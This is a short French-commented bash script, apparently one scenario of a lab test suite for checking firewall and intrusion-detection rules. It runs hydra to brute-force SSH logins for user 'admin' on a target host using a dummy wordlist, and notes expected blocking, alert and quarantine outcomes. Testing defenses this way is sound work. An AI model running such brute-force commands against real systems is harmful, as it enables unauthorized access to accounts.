#!/usr/bin/env bash
# A5 – Force brute SSH depuis le WAN.
# Lancer depuis : Attaquant.  Outil : hydra.
# Attendu A : bloqué.  Attendu B : bloqué, alerte (sid 1000006, 5 tentatives en 60 s), quarantaine.
# Utilise une petite liste de mots de passe factices (wordlist.example.txt).
source "$(dirname "$0")/../config.sh"
avertissement
WORDLIST="${WORDLIST:-$(dirname "$0")/wordlist.example.txt}"
UTILISATEUR="${UTILISATEUR:-admin}"
hydra -l "$UTILISATEUR" -P "$WORDLIST" -t 4 -f "ssh://$WEB"
